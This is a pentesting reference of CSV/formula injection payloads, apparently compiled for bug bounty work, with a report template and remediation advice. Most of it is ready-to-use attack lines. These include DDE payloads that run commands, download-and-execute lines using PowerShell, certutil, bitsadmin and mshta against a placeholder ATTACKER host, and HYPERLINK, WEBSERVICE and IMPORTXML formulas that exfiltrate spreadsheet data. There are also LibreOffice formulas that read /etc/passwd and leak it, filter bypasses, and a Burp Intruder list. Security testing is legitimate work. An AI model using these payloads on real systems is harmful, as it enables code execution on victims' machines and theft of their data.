Here is the **Formula Injection (CSV Injection) payload and test-case reference** in English, using the same grouped plain-text format as the previous lists. Replace `ATTACKER`, `COLLABORATOR_DOMAIN`, `TARGET`, and `OAST_HOST` with your own values.

**Core rule before testing:** Formula Injection is a **client-side** vulnerability. `curl` and Burp Intruder will **not** evaluate formulas. The finding is only real when the **exported file is opened in a spreadsheet application** and the injected cell executes. Do not report “the CSV contains `=1+1`” as a vulnerability without demonstrating evaluation in Excel, LibreOffice, or Google Sheets. Also note that modern Excel shows security warnings for external content — the payload must be paired with a social-engineering narrative, and a click is often required for `HYPERLINK` / DDE payloads.


## 1. Formula-Triggering Prefixes — Baseline Detection

A cell is treated as a formula if it begins with one of these characters (or a tab/CR before them). Send a harmless arithmetic payload first to confirm evaluation **without** triggering commands or network access.

**Linux / generic prefix probes:**

```text
=1+1
+1+1
-1+1
@SUM(1,1)
=10+20
=2+2
```

**Windows / Office-specific probes:**

```text
=1+1
=2+2
=SUM(1,1)
```

**Benign detectable values (WSTG guidance — avoid command execution and uncontrolled network access during detection):**

```text
-1+1
-2+2
```

Source: TORCH CSV injection wiki (`= + - @` triggers, tab/CR before them); WSTG benign formula values (`-1+1`); payload-box basic formulas (`=1+1`, `+1+1`, `-1+1`, `@SUM(1,1)`).

**How to confirm evaluation:** export the CSV, open it in Excel/LibreOffice, and check whether the cell displays `2` instead of the literal `=1+1`. If it displays the literal string, the prefix was neutralized or the application wrapped the value in quotes.


## 2. DDE and Command Execution — Windows Excel

Dynamic Data Exchange (DDE) can execute commands on the victim's machine when the file is opened, **if** the victim accepts Excel's security warnings and DDE launch is enabled.

**Basic DDE / cmd payloads:**

```text
DDE("cmd";"/C calc";"!A0")A0
=cmd|' /C calc'!A0
=cmd|' /C notepad'!'A1'
@SUM(1+9)*cmd|' /C calc'!A0
=10+20+cmd|' /C calc'!A0
```

**Command execution with reconnaissance:**

```text
=cmd|'/c whoami'!A1
=cmd|'/c ipconfig'!A1
=cmd|'/c net user'!A1
=cmd|'/c wmic process call create calc'!A1
```

**RCE — download and execute:**

```text
=cmd|'/C powershell IEX(New-Object Net.WebClient).DownloadString("http://ATTACKER/shell.ps1")'!A0
=cmd|'/c certutil -urlcache -split -f http://ATTACKER/payload.exe C:\temp\payload.exe'!A0
=cmd|'/c bitsadmin /transfer job http://ATTACKER/payload.exe C:\temp\payload.exe'!A0
=cmd|'/c rundll32.exe \\10.0.0.1\3\2\1.dll,0'!_xlbgnm.A1
=cmd|'/c mshta http://ATTACKER/payload.hta'!A0
```

**DDE with PowerShell encoded:**

```text
=DDE("cmd","/C powershell -enc BASE64_PAYLOAD")
```

Source: payload-box DDE and command execution section; honeyvig DDE list; HackTricks DDE RCE with PowerShell Invoke-WebRequest; Cybermes DDE lab examples.


## 3. Formula-Based Evasion — Hiding Commands Inside Benign Calculations

These payloads embed the malicious command inside an arithmetic or conditional formula to evade simple string-based detection.

```text
@SUM(1+9)*cmd|' /C calc'!A0
=10+20+cmd|' /C calc'!A0
=2+5+cmd|' /C calc'!A0
=IF(1=1,cmd|'/c calc'!A1,"false")
=IFERROR(cmd|'/c calc'!A1,"error")
```

Source: payload-box formula-based injection section; HackTricks wordlist (`@SUM(1+9)*cmd...`, `=10+20+cmd...`).


## 4. HYPERLINK and Data Exfiltration

`HYPERLINK` creates a clickable link. When the victim clicks, adjacent cell data is sent to the attacker's server. Modern Excel/Sheets shows a link, but the click requirement makes this a social-engineering step.

**Basic HYPERLINK:**

```text
=HYPERLINK("http://ATTACKER","Click me")
=HYPERLINK("http://ATTACKER?c=","Click Here")
=HYPERLINK("file:///C:/Windows/System32/calc.exe","Click")
```

**Adjacent-cell exfiltration (the classic bug bounty payload):**

```text
=HYPERLINK("https://ATTACKER/?c="&A1,"Click Me")
=HYPERLINK(CONCATENATE("https://ATTACKER/?data=",A1,"::",B1),"Click here")
=HYPERLINK("https://ATTACKER/?a="&A1&"&b="&B1&"&c="&C1,"Link")
=HYPERLINK("https://ATTACKER/?data="&JOIN(",",A1:A100),"Export")
```

**WEBSERVICE / IMPORTXML (auto-firing on open in some configurations):**

```text
=WEBSERVICE("https://ATTACKER/?secret="&A2)
=WEBSERVICE("http://ATTACKER")
=WEBSERVICE(CONCAT("https://ATTACKER/?",CELL("contents",A1)))
=IMPORTXML(CONCAT("https://ATTACKER/",A1),"//a")
=IMPORTXML(CONCAT("http://ATTACKER/?v=",A1),"//a")
=IMPORTXML(CONCAT("https://ATTACKER/?d=",ENCODEURL(A1:A10)),"//a")
=IMPORTFEED("http://ATTACKER/feed.xml")
=IMAGE("https://ATTACKER/?cookie="&A1)
```

Source: payload-box HYPERLINK and data exfiltration section; hack-skills exfiltration block; Azure/Google Sheets auto-firing note (`=WEBSERVICE` / `=IMPORTXML` auto-firing in some configurations).


## 5. Google Sheets and LibreOffice Specific Payloads

**Google Sheets — IMPORTXML (executes on open, no click):**

```text
=IMPORTXML(CONCAT("https://ATTACKER/?d=",ENCODEURL(A1:A10)),"//a")
=IMPORTXML(CONCAT("https://ATTACKER/",A1),"//a")
```

**LibreOffice Calc — WEBSERVICE:**

```text
=WEBSERVICE(CONCAT("https://ATTACKER/?",CELL("contents",A1)))
```

**LibreOffice LFI — read local files and exfiltrate:**

```text
='file:///etc/passwd'#$passwd.A1
=WEBSERVICE(CONCATENATE("http://ATTACKER:8080/",('file:///etc/passwd'#$passwd.A1)))
=WEBSERVICE(CONCATENATE("http://ATTACKER:8080/",('file:///etc/passwd'#$passwd.A1)&CHAR(36)&('file:///etc/passwd'#$passwd.A2)))
```

**LibreOffice DNS exfiltration:**

```text
=WEBSERVICE(CONCATENATE((SUBSTITUTE(MID((ENCODEURL('file:///etc/passwd'#$passwd.A19)),1,41),"%","-")),".ATTACKER_DOMAIN"))
```

Source: HackTricks LibreOffice LFI and DNS exfiltration section; hack-skills Google Sheets `IMPORTXML` and LibreCalc `WEBSERVICE`.


## 6. Bypass Techniques — When `=` Is Filtered

When the application strips or prefixes `=` with a single quote, use alternative starters or encoding to bypass.

**Whitespace / tab prefix:**

```text
 =cmd|'/c calc'!A1
	=cmd|'/c calc'!A1
```

**Single-quote prefix (the application's own mitigation — if it prefixes a quote, the formula may still be interpreted as text, but test whether a leading quote actually neutralizes it):**

```text
'=cmd|'/c calc'!A1
'@SUM(1+1)
'+1+1
```

**Alternative formula starters (when `=` is blocked):**

```text
+HYPERLINK("https://ATTACKER/?c="&A1,"Click")
-HYPERLINK("https://ATTACKER/?c="&A1,"Click")
@HYPERLINK("https://ATTACKER/?c="&A1,"Click")
+cmd|'/c calc'!A1
-2+2
```

**Tab character prefix (payload-box obfuscation):**

```text
	=cmd|'/c calc'!A1
	@SUM(1+1)
	=DDE("cmd";"/C calc";"!A0")
```

**URL-encoded payloads (when the CSV cell is URL-decoded before parsing):**

```text
%3D1%2B1
%3Dcmd%7C%27%2Fc%20calc%27%21A1
%3DDDE%28%22cmd%22%3B%22%2FC%20calc%22%3B%22%21A0%22%29
```

**Newline / carriage return prefix:**

```text
%0A=cmd|'/c calc'!A1
%0D=cmd|'/c calc'!A1
%09=cmd|'/c calc'!A1
```

**`T()` wrapper — escaped equals:**

```text
=T(2+2)
```

Source: payload-box obfuscation section (tab, single quote, URL encoding, newline/CR); hack-skills bypass techniques (whitespace, alternative starters, `=T(2+2)`); HackerOne bypass note (single quote prefix mitigation and semicolon/operator bypass).


## 7. Real Bug Bounty and CVE-Derived Payloads

**Uber — CSV Injection in `business.uber.com` (HackerOne, 2016):** Username field injected with `=cmd|' /C calc'!` and a `HYPERLINK` payload for data exfiltration.

**Revive Adserver — Formula injection via entity names in XLS report exports (HackerOne, 2026):** A low-privileged user with zone-edit permission stored a formula as a zone name; it was included in an advertiser's Conversion Tracking report. Opening the XLS evaluated the formula and altered displayed report contents.

**Consensys / Codefi — CSV Injection at `assets-paris-demo.codefi.network` (HackerOne, 2022):** CSV export interpreted cells starting with `=` as formulas; three impact classes were noted: command execution, data exfiltration, and other attacks.

**HackerOne itself — CSV Injection in the "Download as a CSV" feature:** The export did not properly escape fields; `=1+1` could be replaced with `-2+2` to bypass a filter that only checked for `=`.

**FacturaScripts — CSV formula injection in CSVExport (GHSA-2P5X-4JR6-X5JG):** Low-privileged user plants a payload such as `=SUM(1+1)*cmd|/c calc!` in any text field that ships in the default list export; the admin who triggers the export opens the file and executes the formula.

**Notion — CSV Injection (bounty reported):** The `=1+1` probe was used to confirm formula evaluation in the export.

Source: HackerOne disclosed reports (#Uber, #Revive Adserver, #Consensys, #HackerOne export); FacturaScripts advisory; Notion bounty write-up.


## 8. Test Cases — Where to Inject

Formula Injection lands on whoever downloads the export, often an admin. The following surfaces are high-value.

**User-controlled fields that appear in CSV/XLS/XLSX exports:**

```text
Name / username
Address / company name
Comment / description / memo
Support ticket subject or body
Referral code / coupon code
Invoice memo / order note
Profile bio / display name
Any text field included in a "default list export"
```

**Export surfaces to test:**

```text
/admin/users/export.csv
/report/download
/export
/export.csv
/download
/billing/invoices.csv
/audit-logs/export
/analytics/export
/orders/history.csv
```

**Detection workflow:**

```text
1. Inject =1+1 into a user-controlled field.
2. Trigger the export as an admin.
3. Open the exported file in Excel / LibreOffice / Google Sheets.
4. If the cell displays 2 → formula evaluation confirmed → vulnerable.
5. Escalate to HYPERLINK / WEBSERVICE / DDE payloads for impact.
```

Source: TORCH CSV injection surfaces (reports, audit logs, billing, CRM); OWASP-Hunting attack vectors (export functionality, contact forms, user profile, order history, CRM import/export, billing, survey results); hack-skills Phase 1 detection workflow.


## 9. Burp Intruder Payload List — Direct Load

Load these lines into Intruder’s Simple list, targeting every user-controlled field that appears in a CSV export. Use `Grep - Match` rules on the **exported CSV response** to flag formula characters: `^=`, `^\+`, `^-`, `^@`. Remember: Intruder only confirms the character **reaches** the export; browser/Excel confirmation is still required.

```text
=1+1
+1+1
-1+1
@SUM(1,1)
=10+20
=2+2
=cmd|' /C calc'!A0
=cmd|' /C notepad'!'A1'
@SUM(1+9)*cmd|' /C calc'!A0
=10+20+cmd|' /C calc'!A0
=cmd|'/c whoami'!A1
=cmd|'/C powershell IEX(New-Object Net.WebClient).DownloadString("http://ATTACKER/shell.ps1")'!A0
=cmd|'/c certutil -urlcache -split -f http://ATTACKER/payload.exe C:\temp\payload.exe'!A0
DDE("cmd";"/C calc";"!A0")A0
=DDE("cmd","/C powershell -enc BASE64_PAYLOAD")
=HYPERLINK("http://ATTACKER","Click me")
=HYPERLINK("https://ATTACKER/?c="&A1,"Click Me")
=HYPERLINK(CONCATENATE("https://ATTACKER/?data=",A1,"::",B1),"Click here")
=WEBSERVICE("https://ATTACKER/?secret="&A2)
=IMPORTXML(CONCAT("https://ATTACKER/",A1),"//a")
=IMAGE("https://ATTACKER/?cookie="&A1)
'=cmd|'/c calc'!A1
	=cmd|'/c calc'!A1
+HYPERLINK("https://ATTACKER/?c="&A1,"Click")
@HYPERLINK("https://ATTACKER/?c="&A1,"Click")
%3D1%2B1
%3Dcmd%7C%27%2Fc%20calc%27%21A1
%0A=cmd|'/c calc'!A1
=T(2+2)
```

**Intruder strategy:** first send `=1+1`, `+1+1`, `-1+1`, `@SUM(1,1)` to every field. If any reaches the export unescaped, switch to the `HYPERLINK` exfiltration payload and confirm in a spreadsheet. If `=` is neutralized, switch to the alternative starters (`+`, `-`, `@`) and the tab/quote prefix block. Do not cycle through all payloads blindly — the first four benign probes determine whether formula evaluation is possible at all.


## 10. Final Report Template

**Title**
Formula Injection (CSV Injection) in `[export feature]` leading to `[data exfiltration / command execution]`

**Severity**
`[High / Medium]` — data exfiltration via HYPERLINK is High; command execution via DDE is High–Critical depending on victim interaction. Blind formula injection with no demonstrated impact is typically Medium.

**Summary**
The export at `[endpoint]` includes user-controlled input from `[field]` without neutralizing formula-triggering prefixes (`=`, `+`, `-`, `@`, tab, CR). When an administrator opens the exported CSV/XLSX in a spreadsheet application, the injected formula executes and can exfiltrate adjacent cell data or run commands.

**Affected Asset**
- Export URL: `https://[target]/[export-path]`
- Injection field: `[field]`
- Spreadsheet target: `[Excel / LibreOffice Calc / Google Sheets]`
- Payload used: `[=1+1 probe → HYPERLINK exfiltration → DDE]`

**Steps to Reproduce**
1. Inject the benign probe `=1+1` into `[field]`.
2. Trigger the export as an administrator.
3. Open the exported file in Excel / LibreOffice / Google Sheets.
4. Observe the cell displays `2` instead of the literal string → formula evaluation confirmed.
5. Inject the impact payload `=HYPERLINK("https://COLLABORATOR_DOMAIN/?c="&A1,"Click Me")` and repeat the export.
6. Click the link in the spreadsheet and confirm the adjacent cell data arrives at the OAST listener.

**Impact**
- Exfiltration of adjacent cell data (PII, financial data, internal identifiers) when the victim clicks a HYPERLINK.
- Command execution on the victim's machine via DDE (requires victim to accept Excel warnings).
- Data theft via `WEBSERVICE` / `IMPORTXML` on configurations that auto-fire.
- Persistent compromise if the payload is stored and included in recurring exports.

**Remediation**
- Prefix every cell value that begins with `=`, `+`, `-`, `@`, `\t`, `\r`, or `\n` with a single quote `'` at export time.
- Alternatively, wrap all cell values in double quotes and escape embedded quotes.
- Do not rely on stripping `=` alone — alternative starters (`+`, `-`, `@`) bypass that check.
- Treat all user-supplied data in CSV exports as untrusted; validate on the server side.
- Serve CSV with `Content-Type: text/csv` and `Content-Disposition: attachment`; do not auto-open.
- Educate administrators to verify CSV content before enabling macros or DDE.

**References**
- OWASP WSTG: CSV Injection (WSTG-INPV-21).
- PayloadsAllTheThings: CSV Injection.
- HackTricks: Formula/CSV/Doc/LaTeX/GhostScript Injection.
- HackerOne disclosed reports: Uber CSV Injection, Revive Adserver formula injection, Consensys CSV Injection.
- GHSA-2P5X-4JR6-X5JG (FacturaScripts).
- CWE-1236: Improper Neutralization of Formula Elements in a CSV File.


**Sources used for this reference**
`payload-box/csv-injection-payload-list` (106+ Intruder payloads, DDE, command execution, formula-based evasion, HYPERLINK, WEBSERVICE/IMPORTXML, obfuscation); `honeyvig/csv-injection-payloads` (DDE and cmd list); OWASP-Hunting CSV Injection (attack vectors, testing approach); HackTricks Formula/CSV Injection (DDE, HYPERLINK, RCE, LibreOffice LFI and DNS exfiltration); `zakirkun/oh-my-open-pentest` CSV skill (basic triggers, exfiltration payloads, bypass techniques); WSTG CSV Injection (formula-triggering prefixes, benign probe values); HackerOne disclosed reports (Uber, Revive Adserver, Consensys, HackerOne export); FacturaScripts advisory; HackerOne bypass note (single-quote mitigation, semicolon/operator bypass); Notion bounty write-up.
